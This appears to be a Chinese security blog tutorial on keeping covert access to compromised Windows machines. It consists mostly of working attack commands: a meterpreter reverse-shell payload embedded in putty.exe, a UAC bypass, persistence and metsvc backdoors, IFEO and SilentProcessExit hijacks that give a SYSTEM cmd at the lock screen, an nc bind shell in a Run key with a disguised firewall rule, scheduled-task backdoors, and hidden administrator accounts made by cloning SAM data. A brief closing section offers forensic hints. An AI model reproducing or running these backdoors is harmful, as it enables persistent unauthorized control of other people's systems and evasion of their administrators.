原文地址：http://mp.weixin.qq.com/s?__biz=Mzg5NDgzNjU4Mw==&mid=2247491161&idx=1&sn=d370ffd8c019bba8c11d39748f8ba4a6&chksm=c018d451f76f5d47d8cb071c80c15ba628da6052a01973448d5a3f81bd808d5b5c4374df55b4

# 18 Windows 权限维持实战：meterpreter 后门、IFEO 劫持与隐藏账号

公众号：菜鸟学安全 | 作者：炫彩之星 | 发布时间：2026-12-05 08:30

![封面图](18_Windows_权限维持实战：meterpreter_后门、IFEO_劫持与隐藏账号_img_01.jpg)


![](18_Windows_权限维持实战：meterpreter_后门、IFEO_劫持与隐藏账号_img_02.png)

横向移动拿到管理员权限之后，真正的问题来了：我们总得离开。下次还想用管理员权限进来，难道要重走一遍完整的渗透流程？显然不用——这就是权限维持存在的意义。它是后渗透阶段最关键的一环，做得好能省下大量重复劳动。

这篇把 Windows 上的主流手法过一遍，分三块：meterpreter 自带的两条路（persistence 注册表后门、metsvc 服务后门）以及 AutoRunScript 自动执行；系统工具替换后门（IFEO 劫持 iexplore、narrator、osk、utilman、notepad）；开机自启动项（Run 键挂 nc、schtasks 定时任务、快捷方式劫持、隐藏账号）。

先说清楚：多数手法需要管理员或 SYSTEM 权限；persistence 这类模块特征明显，装杀软的机器上大概率被拦，我实测也确实没成功，过程会如实写下来——踩过的坑比成功的截图更有参考价值。

## 一、meterpreter 的两条路

meterpreter 里的权限维持技术主要两种：persistence（注册表后门）和 metsvc（服务后门）。

**1. persistence：写个 vbs 加一条 Run 键。**

注意这个模块杀软会杀。命令格式如下（win10 64 位用这个 payload，win7 32 位就换对应的）：

```
run persistence -S -U -X -i 5 -p 4444 -r 192.168.231.134 -P windows/meterpreter/reverse_tcp
```

原理说穿了很简单：生成一个脚本、写一条注册表，重启后自动回连一个会话。

先拿 msfvenom 生成一个程序 test.exe：

```
msfvenom -p windows/meterpreter/reverse_tcp lhost=192.168.231.128 lport=4445 -x putty.exe -e x86/shikata_ga_nai -f exe -o test.exe
```

![msfvenom 生成 test.exe](18_Windows_权限维持实战：meterpreter_后门、IFEO_劫持与隐藏账号_img_03.png)

把 test.exe 传进 win7，msf 里起监听——这些都是老生常谈，必须会：

```
use exploit/multi/handler
set lhost 192.168.231.128
set lport 4445
run
```

![返回会话](18_Windows_权限维持实战：meterpreter_后门、IFEO_劫持与隐藏账号_img_04.png)

但这时返回的会话不是 SYSTEM 权限，用 persistence 模块效果会打折，得先提权：

![当前不是 SYSTEM 权限](18_Windows_权限维持实战：meterpreter_后门、IFEO_劫持与隐藏账号_img_05.png)

```
use exploit/windows/local/bypassuac_eventvwr
```

![使用 bypassuac_eventvwr 提权](18_Windows_权限维持实战：meterpreter_后门、IFEO_劫持与隐藏账号_img_06.png)

SYSTEM 到手：

![成功获取 SYSTEM 权限](18_Windows_权限维持实战：meterpreter_后门、IFEO_劫持与隐藏账号_img_07.png)

开始做持久化：

```
run persistence -S -U -X -i 5 -p 4445 -r 192.168.231.134 -P windows/meterpreter/reverse_tcp
```

![执行 persistence 模块](18_Windows_权限维持实战：meterpreter_后门、IFEO_劫持与隐藏账号_img_08.png)

脚本被写到了 C 盘的临时目录：

```
C:\Users\zhian\AppData\Local\Temp\ALOFCgudR.vbs
```

![生成 vbs 脚本](18_Windows_权限维持实战：meterpreter_后门、IFEO_劫持与隐藏账号_img_09.png)

进 shell 确认文件确实在：

```
shell
dir C:\Users\zhian\AppData\Local\Temp\ALOFCgudR.vbs
```

![dir 确认脚本存在](18_Windows_权限维持实战：meterpreter_后门、IFEO_劫持与隐藏账号_img_10.png)

再看注册表有没有写进去：

```
HKLM\Software\Microsoft\Windows\CurrentVersion\Run\SYuKbjqQvEYN
```

![Run 键中已加入自启项](18_Windows_权限维持实战：meterpreter_后门、IFEO_劫持与隐藏账号_img_11.png)

注册表确实加了自启项，但**重启后没有回连**——大概率是火绒拦了。这个模块本来就只适合在没杀软的环境里用。换到 win03 上看得更清楚：

![win03 上的注册表](18_Windows_权限维持实战：meterpreter_后门、IFEO_劫持与隐藏账号_img_12.png)

注册表同样写进去了，重启后依然没跑起来。所以这个模块的结论是：不太靠得住，看下一个。

**2. metsvc：装成一个开机自启的服务。**

metsvc 是 msf 集成的服务型持久化模块，通过服务启动，服务名是 `meterpreter`，执行端口 `31337`。

```
run metsvc -h    # 查看模块信息
run metsvc -A    # 启动服务
run metsvc -r    # 移除服务
```

![metsvc 帮助信息](18_Windows_权限维持实战：meterpreter_后门、IFEO_劫持与隐藏账号_img_13.png)

![metsvc 模块说明](18_Windows_权限维持实战：meterpreter_后门、IFEO_劫持与隐藏账号_img_14.png)

```
run metsvc -A
```

![执行 metsvc -A](18_Windows_权限维持实战：meterpreter_后门、IFEO_劫持与隐藏账号_img_15.png)

服务生成成功，这是一个自启服务：

![metsvc 服务已生成](18_Windows_权限维持实战：meterpreter_后门、IFEO_劫持与隐藏账号_img_16.png)

然后用 bind 方式监听这个端口，就能拿回会话：

```
use exploit/multi/handler
set payload windows/metsvc_bind_tcp
```

**3. AutoRunScript：会话一回来就自动执行。** 思路是把持久化脚本挂在 handler 上，每次拿到 shell 就自动跑一遍。可被 AutoRunScript 执行的命令放在 `metasploit/scripts/meterpreter` 目录下。

persistence 版：

```
use exploit/multi/handler
set payload windows/meterpreter/reverse_tcp
set lhost 192.168.231.128
set lport 5555
set ExitOnSession false
set AutoRunScript persistence -r 192.168.231.128 -p 5556 -U -X -i 30
exploit
```

这里 `-i 30` 是每 30 秒回连一次。

metsvc 版：

```
use exploit/multi/handler
set payload windows/meterpreter/reverse_tcp
set lhost 192.168.231.128
set lport 5555
set ExitOnSession false
set AutoRunScript metsvc -A
exploit
```

攻击手法和前面一致，这里不重复演示。

## 二、系统工具替换后门（IFEO）

这个手法比前面的隐蔽——它不新增任何可疑文件，只是改了系统自带的辅助工具，让它们在启动时带着我们的程序一起跑。

**原理。** 改的是 IFEO（Image File Execution Options）注册表项，默认只有管理员和 SYSTEM 才有权读写，所以前提必须是管理员权限（配合 RDP 拿到 Administrator 权限后做持久化最合适）。

思路：给某个系统程序的 IFEO 项加一个 `debugger` 键值，指向我们的程序——之后只要有人运行那个系统程序，实际跑起来的就是我们指定的东西。

先拿会话，进 shell 解决中文乱码：

```
shell
chcp 65001
```

![进入 shell 会话](18_Windows_权限维持实战：meterpreter_后门、IFEO_劫持与隐藏账号_img_17.png)

以 IE 为例，让它一启动就弹计算器：

```
REG ADD "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options\iexplore.exe" /t REG_SZ /v Debugger /d "C:\Windows\system32\calc.exe" /f
```

![写入 IFEO 键值](18_Windows_权限维持实战：meterpreter_后门、IFEO_劫持与隐藏账号_img_18.png)

（`/t` 指定类型，`/v` 指定键名，`/d` 指定数据。）

**1. iexplore.exe。** 换成 cmd 就是一个 cmd 后门：

```
REG ADD "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options\iexplore.exe" /t REG_SZ /v Debugger /d "C:\Windows\system32\cmd.exe" /f
```

注册表写入成功：

![注册表中已写入 iexplore.exe 项](18_Windows_权限维持实战：meterpreter_后门、IFEO_劫持与隐藏账号_img_19.png)

找到 iexplore.exe 打开它：

![打开 IE](18_Windows_权限维持实战：meterpreter_后门、IFEO_劫持与隐藏账号_img_20.png)

结果弹出来的是计算器，说明劫持生效：

![IE 启动后弹出计算器](18_Windows_权限维持实战：meterpreter_后门、IFEO_劫持与隐藏账号_img_21.png)

**2. narrator（讲述人）。** 这个适合锁屏场景——需要开放 3389。原理是：写入注册表后，在不知道账号密码的情况下，在远程登录界面打开「讲述人」，实际弹出来的是 cmd，而且是最高权限。

```
REG ADD "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options\narrator.exe" /t REG_SZ /v Debugger /d "C:\Windows\system32\cmd.exe" /f
```

先拿一个 SYSTEM 会话：

![SYSTEM 会话](18_Windows_权限维持实战：meterpreter_后门、IFEO_劫持与隐藏账号_img_22.png)

```
shell
chcp 65001
REG ADD "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options\narrator.exe" /t REG_SZ /v Debugger /d "C:\Windows\system32\cmd.exe" /f
```

![写入 narrator 劫持](18_Windows_权限维持实战：meterpreter_后门、IFEO_劫持与隐藏账号_img_23.png)

回 win7 看注册表，已经写进去了：

![注册表中确认 narrator 项](18_Windows_权限维持实战：meterpreter_后门、IFEO_劫持与隐藏账号_img_24.png)

重启后到登录界面测试：

![锁屏/登录界面](18_Windows_权限维持实战：meterpreter_后门、IFEO_劫持与隐藏账号_img_25.png)

点左下角的辅助按钮，选「讲述人」：

![点击讲述人](18_Windows_权限维持实战：meterpreter_后门、IFEO_劫持与隐藏账号_img_26.png)

也可以从远程登录进来测——知道 IP 和 3389 开放就能连：

![远程登录连接](18_Windows_权限维持实战：meterpreter_后门、IFEO_劫持与隐藏账号_img_27.png)

![远程登录界面](18_Windows_权限维持实战：meterpreter_后门、IFEO_劫持与隐藏账号_img_28.png)

连上之后结果一样：弹出 cmd，而且权限是最高权限，持久化目的达成。

**3. osk（屏幕键盘）。** 适用于没有键盘、只能点屏幕的场景：

```
REG ADD "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options\osk.exe" /t REG_SZ /v Debugger /d "C:\Windows\system32\cmd.exe" /f
```

![写入 osk 劫持](18_Windows_权限维持实战：meterpreter_后门、IFEO_劫持与隐藏账号_img_29.png)

写入成功，看效果：

![注册表中确认 osk 项](18_Windows_权限维持实战：meterpreter_后门、IFEO_劫持与隐藏账号_img_30.png)

把后面的路径换成自己留的后门：

```
REG ADD "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options\osk.exe" /t REG_SZ /v Debugger /d "C:\Users\Administrator\Desktop\test1.exe" /f
```

注意桌面路径按实际账号区分：

```
C:\Users\zhian\Desktop
C:\Users\Administrator\Desktop
```

![写入后门路径](18_Windows_权限维持实战：meterpreter_后门、IFEO_劫持与隐藏账号_img_31.png)

退出会话，回 kali 起监听，再点一下屏幕键盘试试：

![点击后返回会话](18_Windows_权限维持实战：meterpreter_后门、IFEO_劫持与隐藏账号_img_32.png)

实验成功——一点就返回会话，持久化达成。

**4. utilman（轻松访问）。** 和讲述人一个思路，点击左下角的「轻松访问」按钮，直接弹出 cmd：

```
REG ADD "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options\utilman.exe" /t REG_SZ /v Debugger /d "C:\Windows\system32\cmd.exe" /f
```

路径同样可以换成木马，点一下就直接返回会话。效果和上面讲述人一致，不再重复贴图。

**5. notepad（SilentProcessExit）。** 这个更巧：打开记事本、编辑完关闭，木马就被执行了。靠的是 SilentProcessExit 机制，要写三条键值：

```
:: 开启全局标志
REG ADD "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options\notepad.exe" /v GlobalFlag /t REG_DWORD /d 512

:: 开启报告模式
reg add "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\SilentProcessExit\notepad.exe" /v ReportingMode /t REG_DWORD /d 1

:: 指定进程退出时要启动的程序
reg add "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\SilentProcessExit\notepad.exe" /v MonitorProcess /t REG_SZ /d "C:\Users\zhian\Desktop\test.exe"
```

桌面路径同样按实际账号替换：

```
C:\Users\zhian\Desktop\test.exe
C:\Users\Administrator\Desktop\test1.exe
```

![写入 notepad 相关键值](18_Windows_权限维持实战：meterpreter_后门、IFEO_劫持与隐藏账号_img_33.png)

确认注册表已写入：

![注册表中确认 SilentProcessExit](18_Windows_权限维持实战：meterpreter_后门、IFEO_劫持与隐藏账号_img_34.png)

打开记事本再关闭：

![打开记事本](18_Windows_权限维持实战：meterpreter_后门、IFEO_劫持与隐藏账号_img_35.png)

![关闭记事本](18_Windows_权限维持实战：meterpreter_后门、IFEO_劫持与隐藏账号_img_36.png)

成功的话，任务管理器里能看到木马进程——我这次没看到，应该是失败了。原理就是这样，这里不再演示。

**6. msf 的 sticky_keys 模块。** msf 提供现成的后渗透模块，自动把辅助功能程序（sethc、osk、utilman 等）替换成 cmd：

```
use post/windows/manage/sticky_keys
```

目标主机屏幕锁定时，执行 utilman 就会弹出一个 SYSTEM 权限的 cmd 窗口。

## 三、开机自启动：Run 键的几种挂法

Run 键是每次登录时按顺序执行的注册表项，是最通用的落点。

**1. nc 后门。** 上传 nc、写 Run 键、开防火墙、重启：

```
upload /home/zhian/redteamtools/nc.exe C:\windows\system32
```

```
reg query HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\run
reg add HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\run /v nc /t REG_SZ /d "C:\windows\system32\nc.exe -Ldp 5555 -e cmd.exe"
reg query HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\run /v nc
```

顺手开个防火墙通道、放行 5555，然后重启：

```
execute -f cmd -i -H
netsh firewall show opmode
netsh firewall add portopening TCP 5555 "QQ" ENABLE ALL
shutdown -r -f -t 0
```

（`execute -f cmd -i -H` 和 shell 效果一样，都是开一个 cmd 通道。）

**2. schtasks 计划任务。** 每分钟跑一次后门：

```
schtasks /create /sc MINUTE /mo 1 /tr C:\Users\Administrator\Desktop\test1.exe /tn test
```

![计划任务创建成功](18_Windows_权限维持实战：meterpreter_后门、IFEO_劫持与隐藏账号_img_37.png)

每分钟返回一个会话。

**3. 快捷方式劫持。** Windows 快捷方式（.lnk）本质是对某个程序或文件位置的引用。改掉目标程序，用户点快捷方式时跑的就是我们的东西：

```
C:\windows\system32\WindowsPowerShell\v1.0\powershell.exe -c "invoke-item '<目标机上的文件路径>'; invoke-item C:\Windows\system32\calc.exe"
```

**4. 后门账号（账号隐藏）。** 建一个 `$` 结尾的账号，用户列表里看不到，但能登录。

```
net user administrator$ 123@abc /add
net localgroup administrators administrator$ /add
```

顺手把 Guest 激活并加进管理员组：

```
net user guest 123@abc
net localgroup administrators guest /add
net user Guest /active:yes
```

![激活 Guest 并加入管理员组](18_Windows_权限维持实战：meterpreter_后门、IFEO_劫持与隐藏账号_img_38.png)

![Guest 已加入管理员组](18_Windows_权限维持实战：meterpreter_后门、IFEO_劫持与隐藏账号_img_39.png)

建一个隐藏账号 admin$：

```
net user admin$ abc@123 /add
net user admin$
```

![创建 admin$ 账号](18_Windows_权限维持实战：meterpreter_后门、IFEO_劫持与隐藏账号_img_40.png)

`net user` 列表里看不到它：

![net user 看不到 admin$](18_Windows_权限维持实战：meterpreter_后门、IFEO_劫持与隐藏账号_img_41.png)

想让它在注册表里也"干净"，要走一套导出导入：

```
1、把 admin$ 的 SAM 项导出为 1.reg（admin$ 对应的 RID 3ec 导出为 2.reg 亦可）
2、把 Administrator（RID 1f4）导出为 3.reg
3、把 2.reg 中 F 值的内容替换成 3.reg 中 F 值的内容
4、删除 admin$ 账号，再导入 1.reg、2.reg
```

![导出 admin$ 与 admin 项](18_Windows_权限维持实战：meterpreter_后门、IFEO_劫持与隐藏账号_img_42.png)

![Administrator 对应 1f4，导出为 3.reg](18_Windows_权限维持实战：meterpreter_后门、IFEO_劫持与隐藏账号_img_43.png)

![导出注册表项](18_Windows_权限维持实战：meterpreter_后门、IFEO_劫持与隐藏账号_img_44.png)

替换 F 值：

![替换 F 值内容](18_Windows_权限维持实战：meterpreter_后门、IFEO_劫持与隐藏账号_img_45.png)

删掉账号后再查，admin 仍在：

```
net user admin$
```

![net user admin$ 仍可查到](18_Windows_权限维持实战：meterpreter_后门、IFEO_劫持与隐藏账号_img_46.png)

```
cd Desktop
regedit /s 1.reg
regedit /s 2.reg
```

![导入两个注册表文件](18_Windows_权限维持实战：meterpreter_后门、IFEO_劫持与隐藏账号_img_47.png)

回到用户管理里找，已经没有 admin 了：

![用户管理中找不到 admin](18_Windows_权限维持实战：meterpreter_后门、IFEO_劫持与隐藏账号_img_48.png)

![注册表中仍可见 admin$ 项](18_Windows_权限维持实战：meterpreter_后门、IFEO_劫持与隐藏账号_img_49.png)

注册表里还能看到 admin$，用户列表里却没有——账号被藏住了。做溯源时可以多留意注册表 SAM 下的内容，这类账号只在这里露头。

## 写在最后

三类手法各有取舍：**meterpreter 自带的**（persistence / metsvc）最省事，但特征明显、最容易被杀，实测 persistence 在装了火绒的机器上重启后就断了；**系统工具替换**（IFEO）最隐蔽，不落地新文件，靠系统自身的调用链触发，utilman / osk / narrator 特别适合锁屏场景；**自启动项**（Run / 计划任务 / 快捷方式 / 隐藏账号）最通用，也是最老的手法。

实战里通常不是只用一种，而是两三种叠着放——一层被发现还有下一层兜底。而做溯源时，按这三类的落点反着查就行：IFEO 和 SilentProcessExit 的键值、Run 键新增项、`meterpreter` 服务名、`net user` 看不到但注册表 SAM 里存在的账号。

内容确实有点多，建议一个个照着试一遍。权限维持这块，动手一次比看十遍管用。
